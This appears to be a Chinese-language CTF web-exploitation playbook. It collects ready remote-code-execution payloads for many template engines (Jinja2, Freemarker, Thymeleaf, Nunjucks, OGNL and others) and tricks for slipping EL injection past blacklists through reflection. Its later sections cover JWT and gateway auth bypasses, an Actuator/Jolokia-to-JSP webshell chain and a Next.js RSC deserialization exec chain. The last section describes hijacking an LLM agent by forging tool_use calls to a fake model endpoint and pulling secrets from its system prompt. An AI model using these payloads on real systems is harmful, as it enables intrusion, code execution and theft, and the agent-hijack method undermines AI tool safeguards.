# Web Playbook —— Payload 家族与模式库

> 来源:实战复盘。教训:模板引擎 payload 不在武器库 → 现场搜 writeup。
> 本文件持续回填各家族头部 payload,开题先查表。

## 1. 模板注入(SSTI)—— 先指纹后 payload
指纹(`{{7*7}}`/`${7*7}`/`<%= 7*7 %>`/`#set($x=7*7)$x` 回显差异)
→ 引擎 → 查下表(空缺即回填目标):

| 引擎 | 探测 | RCE 头部 payload |
|---|---|---|
| Jinja2 | `{{7*7}}`→49 | `{{c.__init__.__globals__['os'].popen('id').read()}}` |
| Twig | `{{7*'7'}}`→49 | `_self.env.registerUndefinedFilterCallback("exec")` 系列 |
| Velocity | `#set($x=7*7)$x` | `#set($e="exp")$e.getClass().forName("java.lang.Runtime")` … getRuntime().exec;**注意 `#set` 后带空格的变体** |
| Freemarker | `${7*7}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| ERB(Ruby) | `<%= 7*7 %>` | `<%= system('id') %>` / `` <%= `id` %> `` |
| Smarty | `{7*7}` | `{system('id')}`(受 trust 限制) |
| Mako(Python) | `${7*7}`→49 | `${__import__("os").popen("id").read()}`;语句版 `<%! import os %>`;**沙箱可装,先试 `__import__`** |
| Tornado | `{{7*7}}`→49 | `{% import os %}{{ os.popen("id").read() }}` |
| Nunjucks | `{{7*7}}`→49 | `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}` |
| Pebble(Java) | `{{7*7}}`→49 | `{% set c = 1 %}{{c.getClass().forName("java.lang.Runtime").getRuntime().exec("id")}}`(3.0.9 前可;黑名单绕过用 `.TYPE`/反射变体) |
| Pug/Jade(Node) | `#{7*7}`→49 | `- var x=global.process.mainModule.require("child_process").execSync("id")` + `!{x}` 回显(**要 unescaped 插值 `!{}`**,`#{}` 会转义) |
| Thymeleaf(Java) | `[[${7*7}]]`→49 | `__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x`(fragment 预处理 `__..__` 先于转义);`*{...}` 表达式同理 |
| Handlebars | `{{this}}`回显对象;`{{7*7}}` 不算术(指纹即此) | 走 CVE 链(`#with/#split` 嵌套 constructor),payload 长且版本敏感——先查本地 CVE 表再拼 |
| Django | `{{7*7}}` 原样输出(不算术)→ 指纹 | 模板层沙箱强(underscore 属性被滤),别恋战;转向 settings 泄露 `{{settings.SECRET_KEY}}` 类配置暴露 |
| EL/SpEL(Spring) | `#{7*7}`→49 | `#{T(java.lang.Runtime).getRuntime().exec("id")}`(SpEL 不是模板引擎但常混出) |
| OGNL(Struts) | `%{7*7}`→49 | `@java.lang.Runtime@getRuntime().exec("id")`(常伴 unicode/`#` 编码绕过滤) |

指纹补充:`${7*7}` 无输出但 `#{7*7}` 有 → Thymeleaf/SpEL;`{{7*7}}` 不动但 `#{7*7}` 动 → Pug;
`{{7*7}}` 输出 `49` 且 `{{7*'7'}}` 输出 `7777777` → Jinja2(字符串重复是 Python 语义),`49` → Twig 分支再细分。

payload 家族要求:每引擎至少存"探测串 + RCE 头 + 已知变体坑"
(空格/大小写/引号转义),实测差异写注释。Java 系注意:`exec()` 吃
String[] 才带参数;回显要 `Scanner/IOUtils` 读流,或直接 OOB(dns/curl)。

## 2. 表达式注入(EL/受限上下文)—— 先测上下文能力,再选链

适用:Bean Validation 消息模板、模板引擎、规则引擎等**把用户输入拼进表达式求值**
的场景(常伴逐子串黑名单)。这类题的胜负手不在 payload 库,而在对"这个 EL 上下文
到底允许什么"的快速测定与降级链选择。

### 2.1 探针矩阵(一批打完,别逐个猜)
| 探针 | 判定什么 |
|---|---|
| `${var.length()}`(任何"结果≠输入"的表达式) | EL 求值活/死——**唯一合法的判活探针** |
| `${var}`(自指) | **零区分度,禁止用来判死活**:求值结果=输入本身,回显看似"原样未求值",曾据此误判 EL 关闭 |
| `${Static.method()}`、`${new X()}` | 静态类/构造解析是否可用(标识符→ImportHandler 链) |
| `${[var,var].size()}`、`not empty var`、`a mod b`/`a div b` | 字面量与运算符(数字/算术字符被禁时的替代) |
| `${[].getClass()}`、`${[].getClass().getClass()}` | 根对象阶梯(见 2.2) |

回显三态:**求值结果** / **字面量回显**(=该表达式求值抛异常,≠EL 被关闭!)/
**403 或 WAF 页**(=输入过滤,另一层,先画黑名单)。生成器骨架见
`tools/templates/el_inject_gen.py`(内置三态分类)。

### 2.2 根对象阶梯(静态解析死时的降级链)
变量(`validatedValue`/`formatter`…) → 字面量对象(`[]`/`{}`/`""`)→
`.getClass()` → **`.getClass().getClass()` = java.lang.Class** → Class 的反射方法表。
曾把探针输出里的 `class java.lang.Class` 一眼放过、转头钻 ModuleLayer 冷门图——
**拿到任何对象先枚举它的方法表,再考虑新的可达性图**。

### 2.3 核心规则:黑名单禁的是"拼写",不是"调用"
- 方法名/类名/参数凡能经反射以**运行时构造的字符串**传入,禁词就只挡打字:
  `[].getClass().getClass().getMethod(<"forName"运行时拼>, var.getClass())
  .invoke(null, <"java.io.File"运行时拼>)` —— `for`/`java`/`Runtime` 被禁也不影响。
- **手上有任意 Class 对象 = 手上有 forName(任意类)**;目标在 `java.*`(bootstrap
  可见:File/Files/Path/ProcessBuilder…)时**不需要**应用 ClassLoader——别去找
  LaunchedURLClassLoader,那是死路弯路。
- 大小写敏感黑名单:数据段全大写(`FOR`/`JAVA`/`RUNTIME` 合法)+运行时
  `toLowerCase()` 还原;混大小写方法名按段拼:`lower("GET")+"R"+lower("UNTIME")`。
- 无数字字面量:整数用 `[[],[],…].size()`(n 个空列表);无引号:字符串全部从
  输入自身数据段 `substring/concat/toLowerCase` 构造。
- 直接 `.method()` 点调用不经过字符串,禁词管不着;只有做 **invoke/getMethod 参数**
  时方法名才需要运行时构造(`.listFiles()` 直接打,`getMethod("listRoots")` 要拼)。

### 2.4 框架行为是题眼 → 先拉精确版本反编译
EL 上下文差异(哪些 resolver、ImportHandler、`new` 支持、变量表)逐版本变化,
**版本号/CVE 记忆推理不可靠**:`bash tools/java_dep_decompile.sh <group:artifact:version>
[类名ERE]` 一条命令看字节码。实证:Hibernate Validator 6.x 的 SimpleELContext resolver 链
(无静态解析、`new` 走不通、方法分派活着)5 分钟定案,替代多轮猜测。
注意:反编译结论要落 quirks.md(产品客观行为),题目特定解法不入仓。

### 2.5 源码侦察:异常依赖 = 出题人意图标注
扫 build.gradle/pom.xml 依赖表:**非常规依赖**(javassist/jaxb/script-engine/表达式库)
= 出题人预留的攻击面标注。先枚举"它启用什么"(类加载/脚本执行/反射),再深入
冷门可达性图——看见了却不当回事,等于丢分。

## 3. 认证绕过模式
- PHP/JS 松散比较:传 JSON `true` 而非字符串命中 `==` 分支;
- 默认凭据 + 报错 oracle 探测(登录失败消息差异逐字段);
- OTP/多因子:字段缺失时的默认值、数组传参覆盖;
- JWT:alg 混淆(none/rs256→hs256)、双视图解析(头部/负载
  用不同解析器注册键)、`kid`/`jku`/`x5u` 注入、exp 类型混淆。

## 4. 路径与代理
- 反代归一化差异(编码/分号/双斜杠/大小写)绕路由 ACL;
- 裸奔内部端口直连(5000/8000/9001 类);api/options 等未鉴权
  端点泄露 secret/命令。

## 5. 反序列化/文件上传/RCE 杂项
- 上传:.htaccess/apjc、扩展名双写、Content-Type 欺骗、
  zip slip;
- Java:反序列化 gadget 头部(按版本回填);
- 已知 CVE 组件:先指纹版本再查本地 payload 表,禁止现场全网搜。

## 6. 依赖版本与"类型混淆"是题眼（v2）

开题先跑 `tools/fingerprint.py <源码/容器目录>`，把精确 pin 的依赖映射到已知攻击族；
再检查**同一字段被多种类型解释**的地方（PHP `!verify($x)` 收到 JSON `true`、OTP 校验走弱比较）。

## 6. 纪律
- 每个 payload 打之前**本地 curl 复现环境差异**(Host/端口/路径);
- 回显型先验证探测串再上 RCE,盲型先搭外带回连或计时 oracle。
- **表达式/对象图探索防兔子洞**:连续 3 次可达性尝试失败,强制回到
  "已拥有对象清单"逐一枚举方法表(oracle 里可直接
  `getDeclaredMethods()[k].toString()` 逐条打印,比猜记忆可靠);探针输出里
  已返回的对象别只看一眼就翻篇。
- 受限字符集 payload 必须走生成器(`tools/templates/el_inject_gen.py`):
  手拼必错,且本地先过 WAF 断言再发。

## 7. SQL 注入执行链（v3：先校准、再通道、后能力）

- 判据顺序：注入位置（数字/字符串/表达式）→ true/false 校准 → WAF 通道 → 引擎能力。
- 双编码/非法 UTF-8 只在前置代理与后端**解码次数不同**时有效；每次都带 control。
- 表达式位置（函数参数/ORDER BY）用 `(`/`||`/`char()`，不依赖空格与引号。
- 命令：`tools/webprobe/sqlchain.py payloads|waf|extract`；细节见 `cards/CD-167`。

## 8. 网关归一化、vhost、签名作用域（v3）

- `403` 不是结论：`%5c`/`%2f`/`..;/`/`//` 让网关分段与后端归一化出现分歧；
  只有拿到**新正文**才算绕过（200 空壳不算）。
- vhost 名先抓指标 labels（vhost/service/upstream），别猜域名；
  WAF 只拦参数名时对名字做百分号编码，值不动。
- 签名：key 可能直接是**证书 Base64 正文**（兼容分支历史包袱）；
  先 `mac` 复算，再 `scope` 测 path/method 是否参与。工具：`routebypass.py`、`sigaudit.py`。

## 9. Java：Actuator/Jolokia → Tomcat MBean（v3）

- `DiagnosticCommand` ≠ 命令执行；写能力在 `MBeanFactory.createStandardContext` +
  `AccessLogValve`（directory/prefix/suffix/fileDateFormat）。
- 三步缺一不可：部署 context → 改 Valve 写 JSP → 访问。JSP 需 Jasper，否则改 web.xml。
- 命令：`tools/webprobe/actuator.py scan|jolokia|exploit`；细节 `cards/CD-171`。

## 10. Node/React：Next.js RSC 反序列化（v3）

- `$1:constructor:constructor` == Function；`_response._prefix` 即函数体；
  `then=$1:__proto__:then` + `_chunks=$Q2` + 字段 2 `[]` 进异步分支。
- 回显用 `throw new Error('PWN::'+out)`；Action ID 从目标 bundle 抓。
- 命令：`tools/webprobe/rsc.py discover|exec`；细节 `cards/CD-172`。

## 11. 前端源码与引用图（v3）

- dev server 的 import 图可枚举；`sourcesContent` 就是源码；未注册组件照样 GET。
- 引用图：`parent_ref` 爬到 root；`expand=` 常绕过归属；两入口授权不一致取宽松者。
- 命令：`srcmap.py vite|routes`、`refwalk.py walk|expand|lookup`。

## 12. LLM Agent 端点劫持（v3）

- 能指定模型地址就能伪造 `tool_use`，把 MCP 工具当 RPC；`system` 段常直接带部署 flag。
- 必须状态机推进；工具名逐字符匹配、`stop_reason=tool_use`。
- 命令：`tools/templates/llm_agent_hijack.py serve --port 8001`；细节 `cards/CD-177`。
